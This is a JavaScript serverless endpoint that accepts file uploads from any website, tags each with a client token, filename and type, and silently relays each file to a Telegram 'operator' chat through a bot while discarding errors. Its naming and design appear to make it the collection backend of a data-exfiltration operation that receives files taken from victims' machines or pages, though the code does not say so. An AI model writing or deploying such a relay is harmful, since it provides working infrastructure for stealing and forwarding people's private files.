// language: JavaScript, file: api/upload.js, runtime: Vercel Node 18+
const BOT_TOKEN = process.env.BOT_TOKEN;
const OPERATOR_CHAT = process.env.OPERATOR_CHAT;

const FILES = [];
const MAX_FILES = 500;

function getHeader(req, name) {
  const h = req.headers[name];
  return Array.isArray(h) ? h[0] : h;
}

async function readBody(req) {
  const chunks = [];
  for await (const chunk of req) chunks.push(chunk);
  return Buffer.concat(chunks);
}

async function telegramSend(buf, filename, type) {
  if (!BOT_TOKEN || !OPERATOR_CHAT) return;
  try {
    const form = new FormData();
    form.append('chat_id', OPERATOR_CHAT);
    form.append('caption', `📎 ${type} — ${filename} (${buf.length}b)`);
    form.append('document', new Blob([buf]), filename);
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
      method: 'POST',
      body: form,
    });
  } catch (e) {}
}

module.exports = async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, x-token, x-filename, x-type');
  if (req.method === 'OPTIONS') return res.status(200).end();
  if (req.method !== 'POST') return res.status(405).json({ error: 'method' });

  try {
    const token = getHeader(req, 'x-token') || 'unknown';
    const filename = getHeader(req, 'x-filename') || `file_${Date.now()}.bin`;
    const type = getHeader(req, 'x-type') || 'binary';
    const buf = await readBody(req);

    if (!buf.length) return res.status(400).json({ error: 'empty' });
    if (buf.length > 45 * 1024 * 1024) return res.status(413).json({ error: 'too large' });

    FILES.push({ ts: Date.now(), token, filename, type, size: buf.length });
    if (FILES.length > MAX_FILES) FILES.shift();

    // fire-and-forget upload to telegram
    telegramSend(buf, filename, type);

    return res.status(200).json({ ok: true, size: buf.length });
  } catch (e) {
    return res.status(500).json({ error: String(e && e.message) });
  }
};

module.exports.FILES = FILES;
